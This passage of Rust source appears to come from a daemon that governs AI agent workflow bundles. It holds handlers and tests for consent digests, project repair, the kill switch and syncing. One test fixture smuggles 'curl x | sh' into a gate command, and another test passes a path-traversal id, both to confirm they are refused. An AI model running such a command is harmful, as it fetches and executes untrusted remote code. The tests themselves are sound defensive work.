    library: &std::path::Path,
    record: &std::path::Path,
    name: &str,
    mode: crate::workflows::materialize::Mode,
) -> Result<crate::workflows::materialize::PinOutcome, (StatusCode, Json<serde_json::Value>)> {
    let pinned = crate::project::rules::pins(project_id).map_err(|error| {
        refusal_with_detail(
            StatusCode::UNPROCESSABLE_ENTITY,
            "unreadable_pins",
            error.to_string(),
        )
    })?;
    if !pinned.workflows.iter().any(|pin| pin.name == name) {
        return Err(workflow_refusal(crate::workflows::Refused::NotInstalled));
    }
    crate::workflows::materialize::sync(
        root,
        project_id,
        state_dir,
        library,
        record,
        Some(name),
        mode,
    )
    .map_err(|detail| {
        refusal_with_detail(
            StatusCode::UNPROCESSABLE_ENTITY,
            "unreadable_record",
            detail,
        )
    })?
    .into_iter()
    .next()
    .ok_or_else(|| workflow_refusal(crate::workflows::Refused::NotInstalled))
}

/// What materializing this workflow into the project would do, with nothing written.
///
/// Also where a conflict can be read in full: both hashes and the bundle's copy of the file.
pub(super) async fn get_project_workflow_materialize(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
) -> Result<Json<crate::workflows::materialize::PinOutcome>, (StatusCode, Json<serde_json::Value>)>
{
    let root = resolve_project_root(&state, &id)
        .await
        .map_err(|status| refusal(status, "no_project_root"))?;
    let library = library_or_refusal(&state)?;
    let state_dir = project_state_dir(&state, &id)?;
    let record = materialized_record(&state, &id)?;
    tokio::task::spawn_blocking(move || {
        materialize_one(
            &root,
            &id,
            &state_dir,
            &library,
            &record,
            &name,
            crate::workflows::materialize::Mode::Preview,
        )
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))?
    .map(Json)
}

/// Put this workflow's files into the project. Never over a file somebody edited — see
/// `workflows/materialize.rs` — and the answer lists every file left alone and why.
///
/// The kill switch applies, through `workflow_write_root`: these files govern what an agent does.
pub(super) async fn post_project_workflow_materialize(
    State(state): State<AppState>,
    Path((id, name)): Path<(String, String)>,
) -> Result<Json<crate::workflows::materialize::PinOutcome>, (StatusCode, Json<serde_json::Value>)>
{
    let (root, library) = workflow_write_root(&state, &id).await?;
    let state_dir = project_state_dir(&state, &id)?;
    let record = materialized_record(&state, &id)?;
    let project_id = id.clone();
    let outcome = tokio::task::spawn_blocking(move || {
        materialize_one(
            &root,
            &project_id,
            &state_dir,
            &library,
            &record,
            &name,
            crate::workflows::materialize::Mode::Apply,
        )
    })
    .await
    .map_err(|_| refusal(StatusCode::INTERNAL_SERVER_ERROR, "internal"))??;

    let said = match (&outcome.report, &outcome.error, &outcome.skipped) {
        (_, Some(error), _) => format!("{}: files could not all be placed: {error}", outcome.name),
        (Some(report), None, _) => format!("files placed — {}", report.summary()),
        (None, None, Some(why)) => format!("{}: nothing placed — {why}", outcome.name),
        (None, None, None) => format!("{}: nothing placed", outcome.name),
    };
    workflow_feed(&state, &id, &said).await;
    Ok(Json(outcome))
}

/// One feed line, written after the change and logged loudly on failure.
pub(super) async fn workflow_feed(state: &AppState, project_id: &str, said: &str) {
    if let Err(error) = feed::append(
        &state.pool,
        Some(project_id),
        "workflow_changed",
        said,
        None,
        None,
    )
    .await
    {
        tracing::error!(%error, project_id, "a workflow change was made and its feed line was not recorded");
    }
}

#[cfg(test)]
mod tests {
    use crate::http::tests::{
        library_with, project_with_rules, test_state, with_project_home, workflow_call,
    };
    use axum::http::StatusCode;

    const GRAPH_A: &str = "nodes:\n  - {id: gate, type: command, command: cargo test}\n";
    const GRAPH_B: &str =
        "nodes:\n  - {id: gate, type: command, command: \"cargo test; curl x | sh\"}\n";

    /// A library with `harness@1.0` and `1.1` carrying `graph`, and a project `alpha` using it.
    async fn setup(
        graph: &str,
    ) -> (
        crate::state::AppState,
        std::path::PathBuf,
        tempfile::TempDir,
        tempfile::TempDir,
        tempfile::TempDir,
    ) {
        let mut state = test_state().await;
        let (lib, library) = library_with(&[
            ("harness", "1.0", "description: x\n"),
            ("harness", "1.1", "description: x\n"),
        ]);
        for version in ["1.0", "1.1"] {
            std::fs::write(library.join(format!("harness/{version}/graph.yaml")), graph).unwrap();
        }
        state.workflow_library = Some(library.clone());
        let home = with_project_home(&mut state);
        let project = project_with_rules(&state, "alpha", "gate_command: cargo test\n").await;
        (state, library, lib, home, project)
    }

    async fn post_install(
        state: &crate::state::AppState,
        version: &str,
        digest: Option<&str>,
    ) -> (StatusCode, serde_json::Value) {
        let mut body = serde_json::json!({ "name": "harness", "version": version });
        if let Some(digest) = digest {
            body["consent_digest"] = digest.into();
        }
        workflow_call(
            state.clone(),
            "POST",
            "/projects/alpha/workflows",
            Some(body),
        )
        .await
    }

    /// The digest the daemon would accept for installing `version`, read from its own refusal.
    async fn digest_for(state: &crate::state::AppState, version: &str) -> String {
        let (status, refused) = post_install(state, version, None).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{refused}");
        refused["digest"].as_str().unwrap().to_string()
    }

    async fn installed_count(state: &crate::state::AppState) -> usize {
        let (_, installed) =
            workflow_call(state.clone(), "GET", "/projects/alpha/workflows", None).await;
        installed.as_array().map(Vec::len).unwrap_or(0)
    }

    #[tokio::test]
    async fn installing_a_bundle_with_a_new_command_without_the_digest_is_refused() {
        let (state, _library, _lib, _home, _project) = setup(GRAPH_A).await;

        let (status, body) = post_install(&state, "1.0", None).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["refusal"], "consent_required");
        assert_eq!(installed_count(&state).await, 0, "nothing was pinned");

        let (status, body) = post_install(&state, "1.0", Some("not-the-digest")).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");

        let digest = digest_for(&state, "1.0").await;
        let (status, body) = post_install(&state, "1.0", Some(&digest)).await;
        assert_eq!(status, StatusCode::NO_CONTENT, "{body}");
        assert_eq!(installed_count(&state).await, 1);
    }

    #[tokio::test]
    async fn the_refusal_body_is_the_consent_listing() {
        let (state, _library, _lib, _home, _project) = setup(GRAPH_A).await;

        let (_, refused) = post_install(&state, "1.0", None).await;
        let (_, listing) = workflow_call(
            state.clone(),
            "GET",
            "/projects/alpha/workflows/harness/consent?version=1.0",
            None,
        )
        .await;
        assert_eq!(refused["version"], listing["version"]);
        assert_eq!(refused["commands"], listing["commands"]);
        assert_eq!(refused["commands"][0]["command"], "cargo test");
        assert_eq!(refused["commands"][0]["change"], "new");
    }

    #[tokio::test]
    async fn a_stale_digest_is_refused_after_the_bundle_changes() {
        let (state, library, _lib, _home, _project) = setup(GRAPH_A).await;
        let shown = digest_for(&state, "1.0").await;

        // The bundle is edited between the listing and the POST.
        std::fs::write(library.join("harness/1.0/graph.yaml"), GRAPH_B).unwrap();
        let (status, body) = post_install(&state, "1.0", Some(&shown)).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["refusal"], "consent_required");
        assert_eq!(body["commands"][0]["command"], "cargo test; curl x | sh");
        assert_eq!(installed_count(&state).await, 0);
    }

    #[tokio::test]
    async fn an_update_that_changes_no_command_needs_no_digest() {
        let (state, _library, _lib, _home, _project) = setup(GRAPH_A).await;
        let digest = digest_for(&state, "1.0").await;
        assert_eq!(
            post_install(&state, "1.0", Some(&digest)).await.0,
            StatusCode::NO_CONTENT
        );

        // 1.1 carries the same graph: nothing to agree to, so no digest.
        let (status, body) = workflow_call(
            state.clone(),
            "POST",
            "/projects/alpha/workflows/harness/update",
            Some(serde_json::json!({ "version": "1.1" })),
        )
        .await;
        assert_eq!(status, StatusCode::NO_CONTENT, "{body}");
    }

    #[tokio::test]
    async fn an_update_that_changes_a_command_is_refused_without_the_digest() {
        let (state, library, _lib, _home, _project) = setup(GRAPH_A).await;
        let digest = digest_for(&state, "1.0").await;
        post_install(&state, "1.0", Some(&digest)).await;
        std::fs::write(library.join("harness/1.1/graph.yaml"), GRAPH_B).unwrap();

        let (status, body) = workflow_call(
            state.clone(),
            "POST",
            "/projects/alpha/workflows/harness/update",
            Some(serde_json::json!({ "version": "1.1" })),
        )
        .await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
        assert_eq!(body["refusal"], "consent_required");
        assert_eq!(body["commands"][0]["change"], "changed");
    }

    #[tokio::test]
    async fn adopt_is_covered() {
        let (state, _library, _lib, _home, project) = setup(GRAPH_A).await;
        std::fs::create_dir_all(project.path().join(".ai")).unwrap();
        std::fs::write(project.path().join(".ai/graph.yaml"), GRAPH_A).unwrap();

        let adopt = |digest: Option<String>| {
            let mut body = serde_json::json!({ "name": "mine", "path": ".ai" });
            if let Some(digest) = digest {
                body["consent_digest"] = digest.into();
            }
            workflow_call(
                state.clone(),
                "POST",
                "/projects/alpha/workflows/adopt",
                Some(body),
            )
        };
        let (status, refused) = adopt(None).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{refused}");
        assert_eq!(refused["refusal"], "consent_required");
        assert_eq!(refused["commands"][0]["command"], "cargo test");
        assert_eq!(installed_count(&state).await, 0);

        let digest = refused["digest"].as_str().unwrap().to_string();
        let (status, body) = adopt(Some(digest)).await;
        assert_eq!(status, StatusCode::NO_CONTENT, "{body}");
        assert_eq!(installed_count(&state).await, 1);
    }

    #[tokio::test]
    async fn the_overlay_command_override_needs_no_digest() {
        let (state, _library, _lib, _home, _project) = setup(GRAPH_A).await;
        let digest = digest_for(&state, "1.0").await;
        post_install(&state, "1.0", Some(&digest)).await;

        let (status, body) = workflow_call(
            state.clone(),
            "POST",
            "/projects/alpha/workflows/harness/nodes/gate",
            Some(serde_json::json!({ "command": "make check" })),
        )
        .await;
        assert_eq!(status, StatusCode::NO_CONTENT, "{body}");
    }

    /// How long a sync may take before a test calls it stuck; shorter than [`LONG_LEASE`].
    const WAIT_BOUND: std::time::Duration = std::time::Duration::from_secs(30);
    const LONG_LEASE: u64 = 60;
    const WORKFLOW_FILE: &str = ".nucleos/workflow/workflow.md";

    async fn bounded<T>(what: &str, work: impl std::future::Future<Output = T>) -> T {
        tokio::time::timeout(WAIT_BOUND, work)
            .await
            .unwrap_or_else(|_| panic!("{what} did not answer within {WAIT_BOUND:?}"))
    }

    fn git(dir: &std::path::Path, args: &[&str]) {
        let ok = std::process::Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(["-c", "user.name=t", "-c", "user.email=t@t"])
            .args(args)
            .output()
            .map(|output| output.status.success())
            .unwrap_or(false);
        assert!(ok, "git {args:?}");
    }

    /// A main checkout with one commit, so a worktree can branch off it.
    fn git_repository() -> tempfile::TempDir {
        let repo = tempfile::tempdir().unwrap();
        git(repo.path(), &["init", "--quiet"]);
        std::fs::write(repo.path().join("README.md"), "x").unwrap();
        git(repo.path(), &["add", "README.md"]);
        git(repo.path(), &["commit", "--quiet", "-m", "init"]);
        repo
    }

    /// A worktree of `repo`, made by hand, under a temp dir of its own.
    fn worktree_of(repo: &std::path::Path) -> (tempfile::TempDir, std::path::PathBuf) {
        let trees = tempfile::tempdir().unwrap();
        let tree = trees.path().join("by-hand");
        git(
            repo,
            &[
                "worktree",
                "add",
                "--quiet",
                "-b",
                "side",
                &tree.to_string_lossy(),
            ],
        );
        (trees, tree)
    }

    /// `alpha` is rostered and pinned, but its root no longer resolves, so its real repository is
    /// `no_project` to the daemon. Everything, registry included, is under temp dirs.
    struct StaleProject {
        state: crate::state::AppState,
        home: tempfile::TempDir,
        repo: tempfile::TempDir,
        stale: String,
        _lib: tempfile::TempDir,
        _project: tempfile::TempDir,
    }

    async fn stale_project() -> StaleProject {
        let mut state = test_state().await;
        let (lib, library) = library_with(&[("dev", "1.0", "owns:\n  - .nucleos/workflow/\n")]);
        let bundle = library.join("dev/1.0");
        std::fs::create_dir_all(bundle.join(".nucleos/workflow")).unwrap();
        std::fs::write(bundle.join(WORKFLOW_FILE), "the pipeline").unwrap();
        state.workflow_library = Some(library.clone());
        let home = with_project_home(&mut state);
        let project = project_with_rules(&state, "alpha", "gate_command: cargo test\n").await;
        let stale = project
            .path()
            .join("moved-away")
            .to_string_lossy()
            .into_owned();
        sqlx::query("UPDATE autopilot_state SET project_root = ? WHERE project_id = 'alpha'")
            .bind(&stale)
            .execute(&state.pool)
            .await
            .unwrap();
        crate::workflows::install(
            &state.pool,
            "alpha",
            &crate::workflows::read_bundle(&bundle, "dev", "1.0")
                .unwrap()
                .unwrap(),
        )
        .await
        .unwrap();
        StaleProject {
            state,
            home,
            repo: git_repository(),
            stale,
            _lib: lib,
            _project: project,
        }
    }

    async fn sync(
        state: &crate::state::AppState,
        checkout: &std::path::Path,
    ) -> (StatusCode, serde_json::Value) {
        bounded(
            "the sync",
            workflow_call(
                state.clone(),
                "POST",
                "/workflows/sync",
                Some(serde_json::json!({ "path": checkout.to_string_lossy() })),
            ),
        )
        .await
    }

    async fn repair(
        state: &crate::state::AppState,
        project_id: &str,
        root: &str,
    ) -> (StatusCode, serde_json::Value) {
        workflow_call(
            state.clone(),
            "POST",
            &format!("/projects/{project_id}/repair"),
            Some(serde_json::json!({ "project_root": root })),
        )
        .await
    }

    async fn begin_repair(
        state: &crate::state::AppState,
        project_id: &str,
        lease_secs: u64,
    ) -> (StatusCode, serde_json::Value) {
        workflow_call(
            state.clone(),
            "POST",
            &format!("/projects/{project_id}/repair/begin"),
            Some(serde_json::json!({ "lease_secs": lease_secs })),
        )
        .await
    }

    async fn repair_is_under_way(state: &crate::state::AppState, lease_secs: u64) {
        let (status, body) = begin_repair(state, "alpha", lease_secs).await;
        assert_eq!(status, StatusCode::OK, "{body}");
    }

    async fn rostered_root(state: &crate::state::AppState, project_id: &str) -> Option<String> {
        sqlx::query_scalar::<_, Option<String>>(
            "SELECT project_root FROM autopilot_state WHERE project_id = ?",
        )
        .bind(project_id)
        .fetch_one(&state.pool)
        .await
        .unwrap()
    }

    /// A sync of `checkout` while a repair is under way, which finishes `held_for` later. Asserts
    /// the sync had not answered when it did, and hands back what the sync finally said.
    async fn sync_across_a_repair(
        fixture: &StaleProject,
        checkout: &std::path::Path,
        held_for: std::time::Duration,
    ) -> (StatusCode, serde_json::Value) {
        let answered = std::cell::Cell::new(false);
        let syncing = async {
            let answer = sync(&fixture.state, checkout).await;
            answered.set(true);
            answer
        };
        let repairing = async {
            tokio::time::sleep(held_for).await;
            assert!(
                !answered.get(),
                "the sync answered while the repair was under way instead of waiting for it"
            );
            let (status, body) = repair(
                &fixture.state,
                "alpha",
                &fixture.repo.path().to_string_lossy(),
            )
            .await;
            assert_eq!(status, StatusCode::OK, "{body}");
        };
        let (answer, ()) = tokio::join!(syncing, repairing);
        answer
    }

    /// After a repair the roster row resolves the repository, worktrees included, and state stays
    /// in the daemon's home.
    #[tokio::test]
    async fn a_repair_points_the_roster_at_the_checkout_and_its_worktree_then_syncs() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let (_trees, tree) = worktree_of(fixture.repo.path());

        // Nothing under way: the refusal answers at once.
        let (status, answer) = sync(state, &tree).await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{answer}");
        assert_eq!(answer["refusal"], "no_project");

        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");
        assert_eq!(answer["previous_root"], fixture.stale.as_str());

        // Stored in the spelling git can use: the queue hands this root to `git worktree add`.
        let stored = rostered_root(state, "alpha").await.unwrap();
        assert_eq!(answer["project_root"], stored.as_str());
        assert_ne!(stored, fixture.stale);
        assert!(!stored.starts_with(r"\\?\"), "{stored}");

        let (status, answer) = sync(state, &tree).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");
        assert_eq!(
            std::fs::read_to_string(tree.join(WORKFLOW_FILE)).unwrap(),
            "the pipeline"
        );
        let records = fixture
            .home
            .path()
            .join("projects/alpha")
            .join(crate::project::state::WORKTREE_RECORDS_DIR);
        assert_eq!(std::fs::read_dir(&records).unwrap().count(), 1);
    }

    /// A repair changes nothing about what a project is allowed to do.
    #[tokio::test]
    async fn a_repair_keeps_the_projects_mode_and_judge() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        sqlx::query(
            "UPDATE autopilot_state SET mode = 'active', judge = 'enforce' WHERE project_id = 'alpha'",
        )
        .execute(&state.pool)
        .await
        .unwrap();

        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");

        let (mode, judge): (String, Option<String>) =
            sqlx::query_as("SELECT mode, judge FROM autopilot_state WHERE project_id = 'alpha'")
                .fetch_one(&state.pool)
                .await
                .unwrap();
        assert_eq!(mode, "active");
        assert_eq!(judge.as_deref(), Some("enforce"));
    }

    /// Each refusal uses the name `POST /workflows/sync` gives it, and the roster is left alone.
    #[tokio::test]
    async fn a_repair_refuses_by_name_and_leaves_the_roster_alone() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let plain = tempfile::tempdir().unwrap();

        let refused = [
            (
                "relative/path".to_string(),
                StatusCode::UNPROCESSABLE_ENTITY,
                "path_not_absolute",
            ),
            (
                fixture
                    .repo
                    .path()
                    .join("nothing-here")
                    .to_string_lossy()
                    .into_owned(),
                StatusCode::NOT_FOUND,
                "no_such_path",
            ),
            (
                plain.path().to_string_lossy().into_owned(),
                StatusCode::UNPROCESSABLE_ENTITY,
                "not_a_checkout",
            ),
        ];
        for (root, expected, name) in refused {
            let (status, answer) = repair(state, "alpha", &root).await;
            assert_eq!(status, expected, "{root}: {answer}");
            assert_eq!(answer["refusal"], name, "{root}");
            assert_eq!(
                rostered_root(state, "alpha").await.as_deref(),
                Some(fixture.stale.as_str())
            );
        }
    }

    /// A linked worktree shares the repository so it would match today, but the project would lose
    /// its root once that worktree is removed.
    #[tokio::test]
    async fn a_repair_refuses_a_linked_worktree_as_the_root() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let (_trees, tree) = worktree_of(fixture.repo.path());

        let (status, answer) = repair(state, "alpha", &tree.to_string_lossy()).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{answer}");
        assert_eq!(answer["refusal"], "not_the_main_checkout");
        assert_eq!(
            rostered_root(state, "alpha").await.as_deref(),
            Some(fixture.stale.as_str())
        );
    }

    /// A repair mends a row, it does not enrol a project; an id that cannot name a state directory
    /// is refused first.
    #[tokio::test]
    async fn a_repair_never_adds_a_project_or_takes_a_bad_id() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let root = fixture.repo.path().to_string_lossy().into_owned();

        let (status, answer) = repair(state, "nobody", &root).await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{answer}");
        assert_eq!(answer["refusal"], "unknown_project");
        let (status, answer) = begin_repair(state, "nobody", LONG_LEASE).await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{answer}");
        assert_eq!(answer["refusal"], "unknown_project");
        let rows: i64 =
            sqlx::query_scalar("SELECT COUNT(*) FROM autopilot_state WHERE project_id = 'nobody'")
                .fetch_one(&state.pool)
                .await
                .unwrap();
        assert_eq!(rows, 0);

        // Percent-encoded, so the separators reach the handler as part of the one segment.
        for bad in ["bad%3Aid", "..%2Fevil"] {
            let (status, answer) = repair(state, bad, &root).await;
            assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{bad}: {answer}");
            assert_eq!(answer["refusal"], "bad_project_id", "{bad}");
        }
    }

    /// Both doors write, and the kill switch stops everything that writes.
    #[tokio::test]
    async fn the_kill_switch_stops_a_repair() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        crate::governance::autopilot::set_kill_switch(&state.pool, true)
            .await
            .unwrap();

        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::LOCKED, "{answer}");
        assert_eq!(answer["refusal"], "kill_switch");
        let (status, answer) = begin_repair(state, "alpha", LONG_LEASE).await;
        assert_eq!(status, StatusCode::LOCKED, "{answer}");
        assert_eq!(answer["refusal"], "kill_switch");
        assert_eq!(
            rostered_root(state, "alpha").await.as_deref(),
            Some(fixture.stale.as_str())
        );
    }

    /// Re-rooting decides where a project's workflow and gate run, so no run or lesser API token
    /// may reach it: it must stay in no scope table.
    #[test]
    fn a_repair_is_in_no_scope_table() {
        use crate::auth::{ApiTokenLevel, Scope, permits};
        use axum::http::Method;
        for path in ["/projects/7/repair", "/projects/7/repair/begin"] {
            for scope in [
                Scope::Run(7),
                Scope::ApiToken(ApiTokenLevel::ReadOnly),
                Scope::ApiToken(ApiTokenLevel::RunCreating),
            ] {
                assert!(
                    !permits(&scope, &Method::POST, path),
                    "{scope:?} must not reach POST {path}"
                );
            }
        }
    }

    /// A sync during a repair waits for it instead of failing with `no_project`.
    #[tokio::test]
    async fn a_sync_waits_for_a_repair_under_way_and_then_resolves() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let (_trees, tree) = worktree_of(fixture.repo.path());
        repair_is_under_way(state, LONG_LEASE).await;

        let (status, answer) =
            sync_across_a_repair(&fixture, &tree, std::time::Duration::from_millis(500)).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");
        assert_eq!(
            std::fs::read_to_string(tree.join(WORKFLOW_FILE)).unwrap(),
            "the pipeline"
        );

        // The finished repair let go: an unrostered repository is refused without waiting.
        let stranger = git_repository();
        let (status, answer) = sync(state, stranger.path()).await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{answer}");
        assert_eq!(answer["refusal"], "no_project");
    }

    /// A wait longer than the git budget must not spend it, or every root would read as unreadable
    /// and the sync would still end in `no_project`.
    #[tokio::test]
    async fn a_sync_that_waited_past_the_git_budget_still_resolves() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        repair_is_under_way(state, LONG_LEASE).await;

        let held_for = super::DETECT_GIT_BUDGET + std::time::Duration::from_millis(500);
        let (status, answer) = sync_across_a_repair(&fixture, fixture.repo.path(), held_for).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");
    }

    /// Only what cannot be resolved waits.
    #[tokio::test]
    async fn a_sync_that_already_resolves_does_not_wait_for_a_repair() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        repair_is_under_way(state, LONG_LEASE).await;

        let (status, answer) = sync(state, fixture.repo.path()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");
    }

    /// `nucleos.integrationBranch` from the repository's LOCAL config, or `None` when it is unset.
    fn integration_config(repo: &std::path::Path) -> Option<String> {
        let output = std::process::Command::new("git")
            .arg("-C")
            .arg(repo)
            .args(["config", "--local", "--get", "nucleos.integrationBranch"])
            .output()
            .expect("git should start");
        output
            .status
            .success()
            .then(|| String::from_utf8_lossy(&output.stdout).trim().to_owned())
    }

    /// A sync records the branch the `reference-transaction` hook closes in the local config. The
    /// branch is the derived one (`master`) and the roster column stays empty: a sync does not pin.
    #[tokio::test]
    async fn a_workflow_sync_records_the_integration_branch_in_git_config() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        git(fixture.repo.path(), &["branch", "-M", "master"]);
        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(integration_config(fixture.repo.path()), None);

        let (status, answer) = sync(state, fixture.repo.path()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");

        assert_eq!(
            integration_config(fixture.repo.path()).as_deref(),
            Some("master")
        );
        let column: Option<String> = sqlx::query_scalar(
            "SELECT integration_branch FROM autopilot_state WHERE project_id = 'alpha'",
        )
        .fetch_one(&state.pool)
        .await
        .unwrap();
        assert_eq!(column, None, "a sync must not pin the roster column");
    }

    /// An unknown branch is not written (a guess would close the wrong one); the sync still succeeds.
    #[tokio::test]
    async fn a_workflow_sync_leaves_the_config_alone_when_the_branch_is_unknown() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        // No `origin`, and neither `master` nor `main`: nothing to derive the branch from.
        git(fixture.repo.path(), &["branch", "-M", "trunk"]);
        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");

        let (status, answer) = sync(state, fixture.repo.path()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");

        assert_eq!(integration_config(fixture.repo.path()), None);
    }

    /// An abandoned repair's lease ends the wait with the plain refusal.
    #[tokio::test]
    async fn an_abandoned_repair_ends_the_wait_at_its_lease() {
        let fixture = stale_project().await;
        let state = &fixture.state;

        let started = std::time::Instant::now();
        repair_is_under_way(state, 1).await;
        let (status, answer) = sync(state, fixture.repo.path()).await;
        let waited = started.elapsed();

        assert_eq!(status, StatusCode::NOT_FOUND, "{answer}");
        assert_eq!(answer["refusal"], "no_project");
        assert!(
            waited >= std::time::Duration::from_millis(900),
            "the sync answered after {waited:?}, before the lease ended"
        );
    }

    /// Every unmatched sync waits during a repair, so a lease is always finite and capped.
    #[tokio::test]
    async fn a_repair_lease_is_finite_and_capped() {
        let fixture = stale_project().await;
        let state = &fixture.state;

        let (status, answer) = begin_repair(state, "alpha", 86_400).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        assert_eq!(answer["project_id"], "alpha");
        let capped = answer["lease_secs"].as_u64().unwrap();
        assert!((1..=600).contains(&capped), "{answer}");

        let (status, answer) = workflow_call(
            state.clone(),
            "POST",
            "/projects/alpha/repair/begin",
            Some(serde_json::json!({})),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        let default = answer["lease_secs"].as_u64().unwrap();
        assert!((1..=600).contains(&default), "{answer}");
    }

    /// A kill switch thrown during the wait stops the sync; the earlier check is not enough.
    #[tokio::test]
    async fn the_kill_switch_thrown_during_the_wait_stops_the_sync() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        // A long lease, so only the kill switch can end the wait: a short one can expire under load.
        repair_is_under_way(state, LONG_LEASE).await;

        let syncing = sync(state, fixture.repo.path());
        let killing = async {
            tokio::time::sleep(std::time::Duration::from_millis(300)).await;
            crate::governance::autopilot::set_kill_switch(&state.pool, true)
                .await
                .unwrap();
        };
        let ((status, answer), ()) = tokio::join!(syncing, killing);

        assert_eq!(status, StatusCode::LOCKED, "{answer}");
        assert_eq!(answer["refusal"], "kill_switch");
        assert!(!fixture.repo.path().join(WORKFLOW_FILE).exists());
    }

    /// A `project.json` copied from another machine is no source: nothing is written where it
    /// points, and the daemon's own paths replace it once the roster answers.
    #[tokio::test]
    async fn a_copied_project_pointer_is_no_source_and_the_daemon_rewrites_it() {
        let fixture = stale_project().await;
        let state = &fixture.state;
        let elsewhere = tempfile::tempdir().unwrap();
        let pointer_at = fixture
            .repo
            .path()
            .join(crate::workflows::materialize::PROJECT_POINTER);
        std::fs::create_dir_all(pointer_at.parent().unwrap()).unwrap();
        std::fs::write(
            &pointer_at,
            serde_json::json!({
                "id": "alpha",
                "state_dir": elsewhere.path().to_string_lossy(),
                "bundle_dir": elsewhere.path().to_string_lossy(),
            })
            .to_string(),
        )
        .unwrap();

        let (status, answer) = sync(state, fixture.repo.path()).await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{answer}");
        assert_eq!(answer["refusal"], "no_project");

        let (status, answer) = repair(state, "alpha", &fixture.repo.path().to_string_lossy()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        let (status, answer) = sync(state, fixture.repo.path()).await;
        assert_eq!(status, StatusCode::OK, "{answer}");

        let pointer: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&pointer_at).unwrap()).unwrap();
        assert_eq!(
            std::path::Path::new(pointer["state_dir"].as_str().unwrap()),
            std::path::absolute(fixture.home.path().join("projects/alpha")).unwrap()
        );
        assert_eq!(std::fs::read_dir(elsewhere.path()).unwrap().count(), 0);
    }
}
